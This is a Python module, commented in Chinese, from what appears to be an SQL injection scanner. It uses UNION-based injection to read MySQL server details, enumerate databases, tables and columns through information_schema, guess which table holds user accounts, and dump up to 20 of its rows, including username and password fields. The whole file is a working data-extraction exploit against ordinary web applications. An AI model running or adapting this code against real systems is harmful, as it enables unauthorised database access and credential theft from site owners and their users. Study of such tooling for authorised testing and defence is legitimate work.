"""基于 UNION 注入的数据库结构与用户数据提取。

层级关系：数据库 -> 表 -> 列 -> 用户表数据。

所有查询都用 ``information_schema`` / 当前库完成，并给每条查询加一个
由 ``CHAR()`` 在数据库里生成的随机前缀（canary），避免把页面回显的
payload 误当成查询结果。
"""

from __future__ import annotations

import re
from dataclasses import dataclass, field
from typing import Callable

from . import payloads
from .http_client import HttpClient, HttpResult, ScanError

# 用户表最多导出的行数，避免在几十万行的表上失控
MAX_USER_ROWS = 20

# 用户表候选：表名/列名打分后达到该阈值才导出
USER_TABLE_MIN_SCORE = 4

USER_TABLE_NAMES = {
    "users",
    "user",
    "accounts",
    "account",
    "admins",
    "admin",
    "members",
    "staff",
}
USER_NAME_COLUMNS = {
    "username",
    "user_name",
    "user",
    "login",
    "login_name",
    "email",
    "name",
}
PASSWORD_COLUMNS = {
    "password",
    "passwd",
    "pass",
    "pwd",
    "password_hash",
    "user_password",
}


@dataclass
class TableInfo:
    name: str
    columns: list[str] = field(default_factory=list)
    rows: list[dict[str, str]] = field(default_factory=list)
    total_rows: int | None = None
    is_user_table: bool = False


@dataclass
class ExtractionResult:
    server: dict[str, str] = field(default_factory=dict)
    databases: list[str] = field(default_factory=list)
    tables: list[TableInfo] = field(default_factory=list)
    user_table: str | None = None
    errors: list[str] = field(default_factory=list)

    @property
    def ok(self) -> bool:
        return bool(self.server or self.tables or self.databases)

    def to_dict(self) -> dict:
        tables = sorted(
            self.tables,
            key=lambda item: (not item.is_user_table, item.name.lower()),
        )
        return {
            "server": self.server,
            "databases": self.databases,
            "user_table": self.user_table,
            "tables": [
                {
                    "name": table.name,
                    "columns": table.columns,
                    "is_user_table": table.is_user_table,
                    "total_rows": table.total_rows,
                    "rows": table.rows,
                }
                for table in tables
            ],
            "errors": self.errors,
        }


def _quote_identifier(name: str) -> str:
    """MySQL 反引号引用。"""
    return "`" + name.replace("`", "``") + "`"


def choose_user_table(tables: dict[str, list[str]]) -> str | None:
    """从表结构里猜一个最像用户表的表。"""
    best_name: str | None = None
    best_score = 0

    for name, columns in tables.items():
        lowered = name.lower()
        column_set = {column.lower() for column in columns}
        score = 0

        if lowered in USER_TABLE_NAMES:
            score += 5
        elif "user" in lowered or "member" in lowered:
            score += 3
        if column_set & USER_NAME_COLUMNS:
            score += 2
        if column_set & PASSWORD_COLUMNS:
            score += 3

        if score > best_score:
            best_name, best_score = name, score

    return best_name if best_score >= USER_TABLE_MIN_SCORE else None


class SchemaExtractor:
    """通过 UNION 注入读取 information_schema 与用户表。"""

    def __init__(
        self,
        client: HttpClient,
        columns: int,
        request: Callable[[str, str], HttpResult],
        log: Callable[[str], None] | None = None,
    ) -> None:
        self.client = client
        self.columns = columns
        self._request = request
        self._log = log or (lambda _msg: None)

    # ------------------------------------------------------------------
    def _query(self, expression: str, canary: str, note: str) -> str | None:
        """执行一条 UNION 表达式查询，返回 canary 之后的内容。

        用 ``CAST(... AS BINARY)`` 包一层：information_schema 的字符串列与业务表
        的列排序规则可能不同，直接 UNION 会报 Illegal mix of collations。
        """
        wrapped = (
            f"CAST(CONCAT({payloads.sql_char_expr(canary)},{expression}) AS BINARY)"
        )
        payload = payloads.union_expr_payload(
            self.client.original_value, self.columns, wrapped
        )
        result = self._request(payload, note)

        # 结果被页面放在 <pre>名字: ...<br />姓氏: ...</pre> 里
        pattern = re.escape(canary) + r"(.*?)(?:<br|</pre>|<|$)"
        match = re.search(pattern, result.text, re.S)
        return match.group(1).strip() if match else None

    def _safe_query(self, expression: str, canary: str, note: str) -> str | None:
        try:
            return self._query(expression, canary, note)
        except ScanError as exc:
            self._log(f"{note} 失败: {exc}")
            return None

    # ------------------------------------------------------------------
    def _read_server_info(self, result: ExtractionResult) -> None:
        expression = (
            "CONCAT(user(),0x7c7c7c,database(),0x7c7c7c,version(),"
            "0x7c7c7c,@@version_comment)"
        )
        raw = self._safe_query(expression, "SQLISCANINF", "提取数据库信息")
        if not raw:
            result.errors.append("未能提取数据库基本信息（user()/database()/version()）")
            return

        parts = raw.split("|||")
        if len(parts) >= 3:
            result.server = {
                "user": parts[0].strip(),
                "database": parts[1].strip(),
                "version": parts[2].strip(),
            }
            if len(parts) >= 4:
                result.server["version_comment"] = parts[3].strip()

    def _read_databases(self, result: ExtractionResult) -> None:
        expression = (
            "(SELECT GROUP_CONCAT(schema_name ORDER BY schema_name SEPARATOR 0x2c) "
            "FROM information_schema.schemata)"
        )
        raw = self._safe_query(expression, "SQLISCANDB", "枚举数据库")
        if raw is None:
            result.errors.append("未能枚举数据库列表")
            return
        result.databases = [name for name in raw.split(",") if name]

    def _read_tables_and_columns(self, result: ExtractionResult) -> dict[str, list[str]]:
        table_expression = (
            "(SELECT GROUP_CONCAT(table_name ORDER BY table_name SEPARATOR 0x2c) "
            "FROM information_schema.tables WHERE table_schema=database())"
        )
        table_raw = self._safe_query(table_expression, "SQLISCANTB", "枚举当前库的表")

        column_expression = (
            "(SELECT GROUP_CONCAT(CONCAT(table_name,0x3a,column_name) "
            "ORDER BY table_name,ordinal_position SEPARATOR 0x2c) "
            "FROM information_schema.columns WHERE table_schema=database())"
        )
        column_raw = self._safe_query(column_expression, "SQLISCANC", "枚举表字段")

        table_names: list[str] = []
        if table_raw:
            table_names.extend(name for name in table_raw.split(",") if name)

        table_columns: dict[str, list[str]] = {}
        if column_raw:
            for item in column_raw.split(","):
                if ":" not in item:
                    continue
                table_name, column_name = item.split(":", 1)
                table_columns.setdefault(table_name, []).append(column_name)

        if not table_names:
            table_names = list(table_columns)
        for name in table_columns:
            if name not in table_names:
                table_names.append(name)

        if not table_names:
            result.errors.append("未能枚举数据库表结构")
        if table_raw is None and column_raw is None:
            result.errors.append("information_schema 查询失败")

        tables: dict[str, list[str]] = {}
        for name in table_names:
            tables[name] = table_columns.get(name, [])
        result.tables = [
            TableInfo(name=name, columns=columns) for name, columns in tables.items()
        ]
        return tables

    def _dump_user_rows(
        self, table: TableInfo, max_rows: int = MAX_USER_ROWS
    ) -> None:
        quoted_table = _quote_identifier(table.name)

        raw_count = self._safe_query(
            f"(SELECT COUNT(*) FROM {quoted_table})",
            "SQLISCANCN",
            f"统计 {table.name} 行数",
        )
        if raw_count and raw_count.isdigit():
            table.total_rows = int(raw_count)

        if not table.columns:
            return

        # IFNULL 保证每个字段都有值，NULL 用字符串 NULL 表示，避免列错位
        column_exprs = ",".join(
            f"IFNULL(CAST({_quote_identifier(column)} AS CHAR),"
            f"{payloads.sql_char_expr('NULL')})"
            for column in table.columns
        )

        limit = max_rows
        if table.total_rows is not None:
            limit = min(table.total_rows, max_rows)

        for offset in range(limit):
            raw_row = self._safe_query(
                f"(SELECT CONCAT_WS(0x7c,{column_exprs}) FROM {quoted_table} "
                f"LIMIT 1 OFFSET {offset})",
                "SQLISCANRW",
                f"提取 {table.name} 第 {offset + 1} 行",
            )
            if raw_row is None:
                break
            values = raw_row.split("|")
            if len(values) < len(table.columns):
                values.extend([""] * (len(table.columns) - len(values)))
            table.rows.append(dict(zip(table.columns, values[: len(table.columns)])))

    # ------------------------------------------------------------------
    def run(self) -> ExtractionResult:
        result = ExtractionResult()
        self._read_server_info(result)
        self._read_databases(result)
        tables = self._read_tables_and_columns(result)

        user_table = choose_user_table(tables)
        result.user_table = user_table
        if user_table is None:
            if tables:
                result.errors.append("未找到明显的用户表，已跳过用户数据导出")
            return result

        for table in result.tables:
            if table.name == user_table:
                table.is_user_table = True
                self._dump_user_rows(table)
                break

        return result
